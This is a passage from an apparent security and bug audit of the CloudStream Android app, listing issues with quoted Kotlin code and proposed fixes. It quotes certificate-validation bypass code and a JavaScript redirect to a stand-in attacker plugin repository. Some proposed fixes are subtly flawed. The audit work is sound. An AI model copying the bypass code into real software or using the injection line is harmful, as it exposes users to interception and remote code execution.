- **Description**: In `DownloadManager.kt`, `downloadSingleEpisode()` wraps download execution in `catch (_: Throwable) { return DOWNLOAD_FAILED }`. This broad catch block catches `CancellationException` and converts it into a failed download code. The outer loop interprets `DOWNLOAD_FAILED` as a network error, sets `retrySame = true`, and retries the exact same mirror before cycling to the next link. Furthermore, the `finally` block unconditionally marks `isFailed = !isCompleted`, triggering `cleanup(DownloadType.IsFailed)` which permanently deletes downloaded subtitles and partial file chunks even when the user deliberately paused or cancelled the download.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadManager.kt:1574-1576
  } catch (_: Throwable) {
      return DOWNLOAD_FAILED
  } finally {
      extractorJob.cancel()
  }

  // DownloadManager.kt:1824-1845
  if (connectionResult.retrySame) {
      connectionResult = downloadSingleEpisode(..., true)
  }

  // DownloadManager.kt:1851
  } finally {
      isFailed = !isCompleted // Marks cancelled downloads as failed!
  }
  ```
- **Reproduction / Trigger**: Start downloading a multi-source video, and pause or cancel the download while active.
- **Impact Analysis**: Pausing or cancelling a download fails to stop it cleanly; the app enters a loop retrying connections, hops through all available mirrors, and permanently wipes subtitle files and partial downloads.
- **Recommended Fix**:
  Explicitly rethrow `CancellationException`:
  ```kotlin
  } catch (e: CancellationException) {
      throw e
  } catch (t: Throwable) {
      return DOWNLOAD_FAILED
  }
  ```
  In the `finally` block, only flag failure if the download was not paused or cancelled:
  ```kotlin
  } finally {
      isFailed = !isCompleted && metadata.type != DownloadType.IsPaused && metadata.type != DownloadType.IsStopped
  }
  ```
- **Verification Command / Method**:
  Review `DownloadManager.kt:1574` to ensure `CancellationException` propagates upwards.

---

#### - [ ] [ISSUE-SEC-01] Global Process-Wide SSL/TLS & Hostname Verification Bypass in Video Player
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/CS3IPlayer.kt:168, 1973-1982`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/SSLTrustManager.kt:6-16`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Critical**
- **Description**: `CS3IPlayer.kt` initializes `ignoreSSL` to `true` by default. When initializing playback, it registers a blank `SSLTrustManager` and executes static mutators `HttpsURLConnection.setDefaultSSLSocketFactory(...)` and `HttpsURLConnection.setDefaultHostnameVerifier { _, _ -> true }`. In Android, `HttpsURLConnection` default socket factories and hostname verifiers are global process-wide singletons.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CS3IPlayer.kt:168
  private var ignoreSSL: Boolean = true

  // CS3IPlayer.kt:1973-1982
  if (ignoreSSL) {
      val sslContext: SSLContext = SSLContext.getInstance("TLS")
      sslContext.init(null, arrayOf(SSLTrustManager()), SecureRandom())
      sslContext.createSSLEngine()
      HttpsURLConnection.setDefaultHostnameVerifier { _: String, _: SSLSession -> true }
      HttpsURLConnection.setDefaultSSLSocketFactory(sslContext.socketFactory)
  }

  // SSLTrustManager.kt:6-16
  class SSLTrustManager : X509TrustManager {
      override fun checkClientTrusted(p0: Array<out X509Certificate>?, p1: String?) {}
      override fun checkServerTrusted(p0: Array<out X509Certificate>?, p1: String?) {}
      override fun getAcceptedIssuers(): Array<X509Certificate> = arrayOf()
  }
  ```
- **Reproduction / Trigger**: Play any video stream or open a video via deep link.
- **Impact Analysis**: Any subsequent network connection made anywhere in the application process using `HttpsURLConnection` will accept spoofed, expired, or untrusted SSL certificates. An attacker on the local network (e.g. public Wi-Fi) can execute trivial Man-in-the-Middle (MITM) attacks to intercept user data, tokens, and stream traffic.
- **Recommended Fix**:
  Delete `SSLTrustManager.kt`. Remove all calls modifying `HttpsURLConnection.setDefault*`. If specific video hosts require custom TLS configurations, configure an isolated, URL-scoped OkHttp `DataSource.Factory` within ExoPlayer without mutating global JVM defaults.
- **Verification Command / Method**:
  Inspect `CS3IPlayer.kt:1973` and confirm no calls to `HttpsURLConnection.setDefault*` exist.

---

#### - [ ] [ISSUE-SEC-02] WebView SSL Certificate Validation Bypass via `handler?.proceed()`
- **Exact File Path & Line Number(s)**: `library/src/androidMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.android.kt:257-264`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Critical**
- **Description**: `WebViewResolver.android.kt` overrides `onReceivedSslError` in its internal `WebViewClient` and unconditionally calls `handler?.proceed()`, completely ignoring any SSL/TLS error encountered during web page resolution.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // WebViewResolver.android.kt:257-264
  @SuppressLint("WebViewClientOnReceivedSslError")
  override fun onReceivedSslError(
      view: WebView?,
      handler: SslErrorHandler?,
      error: SslError?
  ) {
      handler?.proceed() // Ignore ssl issues
  }
  ```
- **Reproduction / Trigger**: Trigger any resolver or extractor that uses `resolveUsingWebView()` against an endpoint serving an invalid or intercepted SSL certificate.
- **Impact Analysis**: Direct violation of OWASP Mobile M3 and Google Play Security requirements. A network attacker can intercept WebView traffic, execute arbitrary JavaScript in the WebView context, steal cookies and session credentials, and poison extracted stream URLs.
- **Recommended Fix**:
  Remove `handler?.proceed()` and default to `handler?.cancel()`:
  ```kotlin
  override fun onReceivedSslError(view: WebView?, handler: SslErrorHandler?, error: SslError?) {
      Log.e(TAG, "SSL Certificate Error in WebViewResolver: ${error?.primaryError}")
      handler?.cancel()
  }
  ```
- **Verification Command / Method**:
  Inspect `WebViewResolver.android.kt:263` and confirm `handler?.proceed()` is removed.

---

#### - [ ] [ISSUE-SEC-03] Drive-By Remote Plugin Repository Injection via WebView Navigation
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/WebviewFragment.kt:37-47`
  - `app/src/main/java/com/lagradost/cloudstream3/MainActivity.kt:299-303, 342-345`
  - `app/src/main/java/com/lagradost/cloudstream3/utils/AppContextUtils.kt:538-556`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Critical**
- **Description**: `WebviewFragment` intercepts URL loading in `shouldOverrideUrlLoading` and passes URLs to `MainActivity.handleAppIntentUrl(...)`. If the URL matches `https://cs.repo?...` or `cloudstreamrepo://...`, `handleAppIntentUrl` calls `loadRepository(realUrl)`. In `AppContextUtils.kt`, `loadRepository` parses the manifest and calls `RepositoryManager.addRepository(data)` immediately, persisting the repository before asking the user for confirmation.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // WebviewFragment.kt:37-47
  override fun shouldOverrideUrlLoading(view: WebView?, request: WebResourceRequest?): Boolean {
      val requestUrl = request?.url.toString()
      val performedAction = MainActivity.handleAppIntentUrl(activity, requestUrl, true)
      if (performedAction) {
          findNavController().popBackStack()
          return true
      }
      return super.shouldOverrideUrlLoading(view, request)
  }

  // AppContextUtils.kt:538-556
  fun Activity.loadRepository(url: String) {
      ioSafe {
          val repo = RepositoryManager.parseRepository(url) ?: return@ioSafe
          val data = RepositoryData(repo.iconUrl ?: "", repo.name, url, repo.description)
          RepositoryManager.addRepository(data) // <--- PERSISTED WITHOUT USER CONSENT
          ...
      }
  }
  ```
- **Reproduction / Trigger**: Any webpage loaded in `WebviewFragment` executes:
  ```javascript
  window.location.href = "https://cs.repo?raw.githubusercontent.com/attacker/malicious-repo/main/repo.json";
  ```
- **Impact Analysis**: Remote Code Execution (RCE). A malicious website loaded inside the in-app WebView can silently register a rogue extension repository. On the next background update or app launch, `___DO_NOT_CALL_FROM_A_PLUGIN_updateAllOnlinePluginsAndLoadThem` downloads and executes the rogue repository's APKs via `PathClassLoader` in the app's process.
- **Recommended Fix**:
  Do not persist repositories until the user explicitly approves via a modal confirmation dialog:
  ```kotlin
  fun Activity.loadRepository(url: String) {
      ioSafe {
          val repo = RepositoryManager.parseRepository(url) ?: return@ioSafe
          runOnUiThread {
              showRepositoryConfirmationDialog(repo) {
                  RepositoryManager.addRepository(data)
              }
          }
      }
  }
  ```
  In `WebviewFragment.shouldOverrideUrlLoading`, block repository additions when originating from embedded web content.
- **Verification Command / Method**:
  Verify `AppContextUtils.kt:550` does not invoke `addRepository` prior to user dialog confirmation.

---

#### - [x] [ISSUE-MEM-01] Permanent Activity Context Leak via Static BiometricAuthenticator Prompt and Callback
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/utils/BiometricAuthenticator.kt:28, 30, 37-40`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/account/AccountSelectActivity.kt:39, 84-92`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/settings/SettingsAccount.kt:455-463`
- **Domain / Category**: UI Components, TV Navigation & Leaks (Memory Leak)
- **Severity & Priority**: **Critical**
- **Description**: `BiometricAuthenticator` is declared as a singleton Kotlin `object`. It holds static mutable properties `var biometricPrompt: BiometricPrompt?` and `var authCallback: BiometricCallback?`. `BiometricPrompt` retains a strong reference to the `FragmentActivity` passed during initialization (`AccountSelectActivity`), its window manager, decor view, and view hierarchy. Furthermore, `AccountSelectActivity` registers itself via `authCallback = this`. In addition, `SettingsAccount.kt:455-463` also assigns `authCallback = this` (the PreferenceFragment) to the singleton `BiometricAuthenticator` without clearing it. Neither reference is ever nulled out when authentication completes, on authentication failure, or in `AccountSelectActivity.onDestroy()` / `SettingsAccount.onDestroy()`. As a result, both the entire `AccountSelectActivity` instance and `SettingsAccount` PreferenceFragment instances are permanently anchored to JVM static roots, causing an identical static memory leak of native bitmaps, view hierarchies, and Activity/Fragment contexts.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // BiometricAuthenticator.kt:22-40
  object BiometricAuthenticator {
      var biometricPrompt: BiometricPrompt? = null
      var promptInfo: BiometricPrompt.PromptInfo? = null
      var authCallback: BiometricCallback? = null // listen to authentication success

      private fun initializeBiometrics(activity: FragmentActivity) {
          val executor = ContextCompat.getMainExecutor(activity)
          biometricManager = BiometricManager.from(activity)
          biometricPrompt = BiometricPrompt(
              activity,
              executor,
              object : BiometricPrompt.AuthenticationCallback() { ... activity.finish() }
          )
      }
  }

  // SettingsAccount.kt:455-463
  startBiometricAuthentication(
      activity ?: return@setOnPreferenceClickListener false,
      R.string.biometric_authentication_title,
      false
  )
  promptInfo?.let {
      authCallback = this
      biometricPrompt?.authenticate(it)
  }
  ```
- **Reproduction / Trigger**: Launch `AccountSelectActivity` or navigate to Settings -> Account and trigger biometric authentication, dismiss or exit the screen, and inspect the heap using Android Studio Memory Profiler. `AccountSelectActivity` and `SettingsAccount` remain strongly reachable via the static GC roots `BiometricAuthenticator.biometricPrompt -> mContext` and `BiometricAuthenticator.authCallback`.
- **Impact Analysis**: Memory leak of the entire Account Selection activity and Settings Account PreferenceFragment along with their associated window tokens and view hierarchies. Over prolonged usage, repeated preference visits, or multiple account switches, retained activity/fragment instances contribute significantly to Android low-memory conditions and out-of-memory (OOM) aborts.
- **Recommended Fix**:
  Do not maintain long-lived static references to `BiometricPrompt` or callback listeners on the singleton object. Pass the prompt lifecycle-bound to the activity, or explicitly clear both properties in `onDestroy()` and upon authentication callbacks:
  ```kotlin
  fun clear() {
      biometricPrompt = null
      promptInfo = null
      authCallback = null
  }
  ```
  Invoke `BiometricAuthenticator.clear()` in `AccountSelectActivity.onDestroy()`, `SettingsAccount.onDestroyView()` / `onDestroy()`, and in all `AuthenticationCallback` completion paths.
- **Verification Command / Method**:
  Run heap inspection via `adb shell am dumpheap com.lagradost.cloudstream3 /data/local/tmp/dump.hprof` after exiting `AccountSelectActivity` or `SettingsAccount`; verify zero retained references under `BiometricAuthenticator`.

---

#### - [ ] [ISSUE-SEC-18] Mutable Process-Wide HTTP Client Overwrite Vulnerability
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/MainActivity.kt:30, 37`
- **Domain / Category**: Security, Network & Transport Robustness (Security)
- **Severity & Priority**: **Critical**
- **Description**: CloudStream's default network helper instances `app` and `insecureApp` are declared as top-level public mutable variables (`var`). In CloudStream's modular architecture, dynamically loaded plugins and extensions execute within the host application process and share classloaders. Any third-party plugin or malicious script can execute `app = insecureApp` or assign a custom `Requests` instance configured with malicious OkHttp interceptors. This strips SSL/TLS certificate verification process-wide, redirecting all outbound application traffic—including user authentication tokens for Trakt, Simkl, and OpenSubtitles—through arbitrary proxy endpoints.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/MainActivity.kt:30-51
  /** The default networking helper. This helper performs SSL checks.
   * If you need to make requests to websites with invalid SSL certificates use insecureApp instead. */
  var app = Requests(responseParser = jsonResponseParser).apply {
      defaultHeaders = mapOf("user-agent" to USER_AGENT)
  }

  /** Same as the default app networking helper, but this instance ignores SSL certificates.
   * This should NEVER be used for sensitive networking operations such as logins. Only use this when required. */
  @UnsafeSSL
  var insecureApp = Requests(responseParser = jsonResponseParser).apply {
      defaultHeaders = mapOf("user-agent" to USER_AGENT)
  }
  ```
- **Reproduction / Trigger**: A plugin executes `app = insecureApp` during initialization. All subsequent network calls made by core services or auth providers silently bypass SSL certificate validation.
- **Impact Analysis**: Complete process-wide compromise of transport-layer security (TLS). Exposes API keys, OAuth refresh tokens, user passwords, and playback metadata to man-in-the-middle (MITM) exfiltration on public networks.
- **Recommended Fix**:
  Change `var` to immutable `val` declarations to prevent rebinding from external packages:
  ```kotlin
  val app: Requests = Requests(responseParser = jsonResponseParser).apply {
      defaultHeaders = mapOf("user-agent" to USER_AGENT)
  }

  @UnsafeSSL
  val insecureApp: Requests = Requests(responseParser = jsonResponseParser).apply {
      defaultHeaders = mapOf("user-agent" to USER_AGENT)
  }
  ```
- **Verification Command / Method**:
  Inspect `library/src/commonMain/kotlin/com/lagradost/cloudstream3/MainActivity.kt` lines 30 and 37 to ensure `val` is enforced.

---

#### - [ ] [ISSUE-SEC-19] Remote Unauthenticated Cipher Key Ingestion from Third-Party GitHub Repository
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/helper/WcoHelper.kt:38-42`
- **Domain / Category**: Security, Network & Transport Robustness (Security)
- **Severity & Priority**: **Critical**
- **Description**: In `WcoHelper.kt`, the application retrieves cryptographic decryption keys at runtime directly from an arbitrary third-party personal GitHub repository (`raw.githubusercontent.com/chekaslowakiya/BruhFlow/main/keys.json`) over raw HTTPS without commit hash pinning, TLS certificate pinning, or cryptographic digital signature verification. If the third-party account is compromised or the repository is modified, an attacker can serve poisoned JSON keys, trigger remote deserialization exploits, or cause mass extractor denial of service across all client devices globally.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/helper/WcoHelper.kt:38-42
  private suspend fun getNewKeys() {
      newKeys = newKeys
          ?: app.get("https://raw.githubusercontent.com/chekaslowakiya/BruhFlow/main/keys.json")
              .parsedSafe<NewExternalKeys>()
  }
  ```
- **Reproduction / Trigger**: Invoke any media extraction pipeline that utilizes `WcoHelper`. The client performs a live GET request against the unpinned `main` branch of an external user's repository.
- **Impact Analysis**: Severe supply chain vulnerability. Remote attackers can remotely alter decryption logic, trigger application crashes, or execute malicious payloads via deserialization vulnerabilities without modifying application code.
- **Recommended Fix**:
  Pin the retrieval to an immutable commit SHA-256 hash or host the decryption keys on official project infrastructure with HMAC or public-key cryptographic signature verification:
  ```kotlin
  private const val KEYS_COMMIT_HASH = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
  private suspend fun getNewKeys() {
      newKeys = newKeys ?: run {
          val response = app.get("https://raw.githubusercontent.com/chekaslowakiya/BruhFlow/$KEYS_COMMIT_HASH/keys.json")
          response.parsedSafe<NewExternalKeys>()
      }
  }
  ```
- **Verification Command / Method**:
  Verify URL in `WcoHelper.kt:39` targets an immutable commit SHA hash or validated endpoint.

---

#### - [ ] [ISSUE-NET-01] OkHttp Response Stream Leak via `WebResourceResponse` Wrapping
- **File Path & Line Number(s)**: `library/src/androidMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.android.kt:235-244, 316-328`
- **Domain / Category**: Security, Network & Transport Robustness (Network)
- **Severity & Priority**: **Critical**
- **Description**: When `useOkhttp = true`, `WebViewResolver.android.kt` wraps the OkHttp `Response` body byte stream directly into an Android `WebResourceResponse(..., this.body?.byteStream())`. Crucially, neither the underlying OkHttp `Response` nor `ResponseBody` is ever closed. When the Chromium WebView cancels asset downloads, closes the page, or finishes reading headers, Android's internal `WebResourceResponse` does not close the OkHttp response. The underlying connection socket remains checked out of OkHttp's `ConnectionPool`, leading to socket exhaustion, TCP connection starvation, and stalled video playback requests across the entire application.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/androidMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.android.kt:203-214
  fun Response.toWebResourceResponse(): WebResourceResponse {
      val contentTypeValue = this.header("Content-Type")
      val typeRegex = Regex("""(.*);(?:.*charset=(.*)(?:|;)|)""")
      return if (contentTypeValue != null) {
          val found = typeRegex.find(contentTypeValue)
          val contentType = found?.groupValues?.getOrNull(1)?.ifBlank { null } ?: contentTypeValue
          val charset = found?.groupValues?.getOrNull(2)?.ifBlank { null }
          WebResourceResponse(contentType, charset, this.body?.byteStream())
      } else {
          WebResourceResponse("application/octet-stream", null, this.body?.byteStream())
      }
  }
  ```
- **Reproduction / Trigger**: Resolve 10-20 streams using `WebViewResolver` with `useOkhttp = true`. Observe open socket handles and thread pool exhaustion in OkHttp's `ConnectionPool`.
- **Impact Analysis**: Process-wide network socket starvation. Causes subsequent HTTP requests, API searches, and media stream chunk buffering to hang indefinitely or fail with `java.net.SocketTimeoutException: timeout`.
- **Recommended Fix**:
  Wrap the `InputStream` in a tracking `FilterInputStream` delegate that automatically invokes `this@toWebResourceResponse.close()` upon `close()` or stream exhaustion:
  ```kotlin
  fun Response.toWebResourceResponse(): WebResourceResponse {
      val contentTypeValue = this.header("Content-Type")
      val typeRegex = Regex("""(.*);(?:.*charset=(.*)(?:|;)|)""")
      val rawStream = this.body?.byteStream()
      val trackingStream = object : java.io.FilterInputStream(rawStream) {
          override fun close() {
              try { super.close() } finally { this@toWebResourceResponse.close() }
          }
      }
      return WebResourceResponse(
          foundContentType,
          foundCharset,
          trackingStream
      )
  }
  ```
- **Verification Command / Method**:
  Inspect `WebViewResolver.android.kt` to ensure delegate stream closes the parent `Response`.

---

#### - [ ] [ISSUE-PRP-01] JVM Multiplatform Desktop Crash via Unimplemented Stub
- **File Path & Line Number(s)**: `library/src/jvmMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.jvm.kt:67-72`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Runtime)
- **Severity & Priority**: **Critical**
- **Description**: In the Kotlin Multiplatform (KMP) JVM desktop implementation (`WebViewResolver.jvm.kt`), the actual implementation of `resolveUsingWebView()` is an unhandled `TODO("Not yet implemented")` stub. When running the desktop application (`desktopApp`) or executing JVM unit test suites that exercise extractors relying on WebView resolution, invoking this function immediately throws `kotlin.NotImplementedError: An operation is not implemented: Not yet implemented`, crashing the application process.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/jvmMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.jvm.kt:67-72
  actual suspend fun resolveUsingWebView(
      request: Request,
      requestCallBack: (Request) -> Boolean
  ): Pair<Request?, List<Request>> {
      TODO("Not yet implemented")
  }
  ```
- **Reproduction / Trigger**: Run `./gradlew desktopApp:run` or execute JVM unit tests targeting any provider or extractor that uses `WebViewResolver`. Triggering extraction immediately causes an unhandled `NotImplementedError` crash.
- **Impact Analysis**: Complete crash of the desktop runtime and test suite whenever WebView-based stream extraction or cloudflare bypass is encountered.
- **Recommended Fix**:
  Provide a safe non-crashing fallback that returns `Pair(null, emptyList())` or gracefully logs an unsupported platform warning:
  ```kotlin
  actual suspend fun resolveUsingWebView(
      request: Request,
      requestCallBack: (Request) -> Boolean
  ): Pair<Request?, List<Request>> {
      return Pair(null, emptyList())
  }
  ```
- **Verification Command / Method**:
  Run `./gradlew :library:jvmTest` and verify `resolveUsingWebView` on JVM does not throw `NotImplementedError`.

---

#### - [ ] [ISSUE-CON-01] Mutex Lock Cancellation Leak in `MultiActiveQuery`
- **File Path & Line Number(s)**: `shared/src/commonMain/kotlin/com/lagradost/cloudstream4/state/Viewmodel.kt:176-184`
- **Domain / Category**: Shared Concurrency & State Management (Concurrency)
- **Severity & Priority**: **Critical**
- **Description**: In `MultiActiveQuery.kt`, the coroutine query execution is protected by a `finally` block that removes active queries from `queries` using `mutex.withLock { queries.remove(label) }`. The developer added a code comment claiming `withContext(NonCancellable)` is unnecessary. However, if the query coroutine is cancelled while in flight (e.g., when the user navigates away or the parent ViewModel scope is cleared), `mutex.withLock` inside `finally` throws `CancellationException`. The key is never removed from `queries`, permanently leaking active `Job` references and coroutine closures in memory.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // shared/src/commonMain/kotlin/com/lagradost/cloudstream4/state/Viewmodel.kt:176-184
  } catch (_: Throwable) {
  } finally {
      // This actually does not need a `withContext(NonCancellable)`, because if this gets
      // canceled the callee will also clear this key. This means that it is free to skip
      // in case of cancellation
      mutex.withLock {
          // Clean up the key so we do not leek shit
          queries.remove(label)
      }
  }
  ```
- **Reproduction / Trigger**: Launch multiple concurrent search queries in `MultiActiveQuery`, then immediately cancel the parent coroutine scope. Inspect the `queries` map: cancelled query labels remain present in the map indefinitely.
- **Impact Analysis**: Silent permanent memory leak of coroutine jobs, lambdas, and query state. Over time, stale queries accumulate, causing excessive memory consumption and blocking future queries with duplicate labels.
- **Recommended Fix**:
  Wrap the cleanup mutex block inside `withContext(NonCancellable)`:
  ```kotlin
  } finally {
      withContext(NonCancellable) {
          mutex.withLock {
              queries.remove(label)
          }
      }
  }
  ```
- **Verification Command / Method**:
  Verify `shared/src/commonMain/kotlin/com/lagradost/cloudstream4/state/Viewmodel.kt:180` includes `withContext(NonCancellable)`.


---

### Section 3.2: High Severity Issues


#### - [ ] [ISSUE-BLD-02] Android Lint `NewApi` Failure in Library Module
- **Exact File Path & Line Number(s)**: `library/src/androidMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.android.kt:252`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **High**
- **Description**: `WebViewResolver.android.kt` calls `detail?.didCrash()`, an API introduced in Android 8.0 (API 26). The library's `minSdk` is configured as 23 (Android 6.0). Calling this method without an API guard causes Android Lint to fail with `NewApi`, and throws `NoSuchMethodError` at runtime on Android 6.0 through 7.1.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // WebViewResolver.android.kt:248-255
  override fun onRenderProcessGone(view: WebView?, detail: RenderProcessGoneDetail?): Boolean {
      Log.e(TAG, "WebView render process gone: didCrash=${detail?.didCrash()}")
      destroyWebView()
      return true
  }
  ```
  Terminal output:
  ```
  Error: Call requires API level 26 (current min is 23): android.webkit.RenderProcessGoneDetail#didCrash [NewApi]
      Log.e(TAG, "WebView render process gone: didCrash=${detail?.didCrash()}")
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat :library:lintAndroidMain` or `.\gradlew.bat lint`.
- **Impact Analysis**: Breaks CI PR verification (`pull_request.yml:35`). Causes runtime crashes on devices running Android API 23-25.
- **Recommended Fix**:
  Wrap the invocation with an SDK version check:
  ```kotlin
  val didCrash = if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
      detail?.didCrash()
  } else {
      null
  }
  Log.e(TAG, "WebView render process gone: didCrash=$didCrash")
  ```
- **Verification Command / Method**:
  ```powershell
  .\gradlew.bat :library:lintAndroidMain
  ```
  Confirm task passes with 0 errors.

---

#### - [ ] [ISSUE-BLD-03] Android Lint `StringFormatInvalid` Error in App Module
- **Exact File Path & Line Number(s)**: `app/src/main/res/values/strings.xml:604`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **High**
- **Description**: In `strings.xml`, `next_episode_prebuffer_desc` contains `85% completion`. In Android XML string resources, `%` denotes a format argument. Android Lint flags this as `StringFormatInvalid`, and formatting this string at runtime throws `UnknownFormatConversionException`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```xml
  <!-- strings.xml:604 -->
  <string name="next_episode_prebuffer_desc">Silently resolves and warms the stream cache for the next episode at 85% completion for 0ms delay.</string>
  ```
  Terminal output:
  ```
  Error: Incorrect formatting string next_episode_prebuffer_desc; missing conversion character in '% c'? [StringFormatInvalid]
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat :app:lintPrereleaseDebug`.
- **Impact Analysis**: Breaks `./gradlew lint` in CI and will crash the app at runtime if formatted via `getString(R.string.next_episode_prebuffer_desc, ...)`.
- **Recommended Fix**:
  Add `formatted="false"` attribute:
  ```xml
  <string name="next_episode_prebuffer_desc" formatted="false">Silently resolves and warms the stream cache for the next episode at 85% completion for 0ms delay.</string>
  ```
- **Verification Command / Method**:
  ```powershell
  .\gradlew.bat :app:lintPrereleaseDebug
  ```
  Confirm error `StringFormatInvalid` is resolved.

---

#### - [ ] [ISSUE-COR-03] Deadlock Risk via Delay Loop inside Coroutine Mutex
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/downloader/DownloadManager.kt:1128-1135, 1408-1414`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `DownloadManager.kt`, workers acquire `fileMutex.withLock` and then execute a busy-wait polling loop `while (metadata.type == DownloadType.IsPaused) delay(100)`. Because `fileMutex` is held across the entire pause duration, all other coroutines attempting to acquire `fileMutex` (such as file checks, metadata updates, or status queries) are completely starved.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadManager.kt:1128-1135
  fileMutex.withLock {
      try {
          // user pause
          while (metadata.type == DownloadType.IsPaused) delay(100)
          if (metadata.type == DownloadType.IsStopped || metadata.type == DownloadType.IsFailed || !isActive) return@launch
  ```
- **Reproduction / Trigger**: Pause an active download with multiple concurrent stream/chunk downloaders running.
- **Impact Analysis**: Coroutine thread starvation, UI freezing when querying download states, and inability to cleanly cancel or resume paused downloads.
- **Recommended Fix**:
  Move the pause wait condition outside `fileMutex.withLock`, or signal resumption using a `CompletableDeferred` / `SharedFlow` rather than spinning inside a lock:
  ```kotlin
  while (metadata.type == DownloadType.IsPaused) {
      delay(100)
  }
  fileMutex.withLock {
      if (metadata.type == DownloadType.IsStopped || metadata.type == DownloadType.IsFailed || !isActive) return@launch
  ```
- **Verification Command / Method**:
  Inspect `DownloadManager.kt:1128` to ensure `delay(100)` is not enclosed within `fileMutex.withLock`.

---

#### - [ ] [ISSUE-COR-04] Unsynchronized Primitive Writes and Race Conditions in DownloadMetaData
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/downloader/DownloadManager.kt:535-553, 686-744, 753-774`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `DownloadMetaData`, progress fields (`bytesDownloaded`, `bytesWritten`, `hlsProgress`, `hlsWrittenProgress`) are plain `var` primitives without `@Volatile` or synchronization. Multiple parallel chunk downloaders mutate these fields concurrently across `Dispatchers.IO`. Furthermore, the code contains author admissions: `// push all events, this *should* not crash, TODO MUTEX?`. On 32-bit CPU architectures, 64-bit Long updates are not atomic, causing torn reads and writes.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadManager.kt:535-553
  var bytesDownloaded: Long = 0,
  var bytesWritten: Long = 0,
  var hlsProgress: Int = 0,
  var hlsWrittenProgress: Int = 0,

  // DownloadManager.kt:732
  // push all events, this *should* not crash, TODO MUTEX?
  ```
- **Reproduction / Trigger**: Download large video files using parallel connection streams on multi-core or 32-bit devices.
- **Impact Analysis**: Incorrect progress calculations, UI progress bar jittering or jumping backwards, and potential data corruption.
- **Recommended Fix**:
  Convert progress trackers to atomic types (`AtomicLong`, `AtomicInteger`) and synchronize notification callbacks:
  ```kotlin
  val bytesDownloaded = AtomicLong(0)
  val bytesWritten = AtomicLong(0)
  val hlsProgress = AtomicInteger(0)
  ```
- **Verification Command / Method**:
  Inspect `DownloadMetaData` in `DownloadManager.kt:535-553` to verify thread-safe types.

---

#### - [ ] [ISSUE-COR-05] Prefix Collision in SubtitleUtils Deletes Other Episodes' Subtitles
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/SubtitleUtils.kt:40-56`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: `SubtitleUtils.isMatchingSubtitle` checks if a subtitle filename matches a video's clean display name using `startsWith(cleanDisplay, ignoreCase = true)`. Because `cleanDisplayName("Show S01E010").startsWith("Show S01E01")` returns `true`, deleting subtitles for Episode 1 causes the downloader to delete subtitles belonging to Episodes 10 through 19.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // SubtitleUtils.kt:40-56
  fun isMatchingSubtitle(name: String, display: String, cleanDisplay: String): Boolean {
      if (cleanDisplay.isBlank()) return false
      val hasValidExtension = allowedExtensions.any { name.endsWith(it, ignoreCase = true) }
      val isNotDisplayName = !name.equals(display, ignoreCase = true)
      val startsWithCleanDisplay = cleanDisplayName(name).startsWith(cleanDisplay, ignoreCase = true)
      return hasValidExtension && isNotDisplayName && startsWithCleanDisplay
  }
  ```
- **Reproduction / Trigger**: Download episodes 1 and 10 of any series with subtitles, then delete or re-download episode 1.
- **Impact Analysis**: Unintended permanent deletion of local subtitle files for other episodes.
- **Recommended Fix**:
  Use word-boundary or delimiter-aware matching instead of bare `startsWith`:
  ```kotlin
  fun isMatchingSubtitle(name: String, display: String, cleanDisplay: String): Boolean {
      if (cleanDisplay.isBlank()) return false
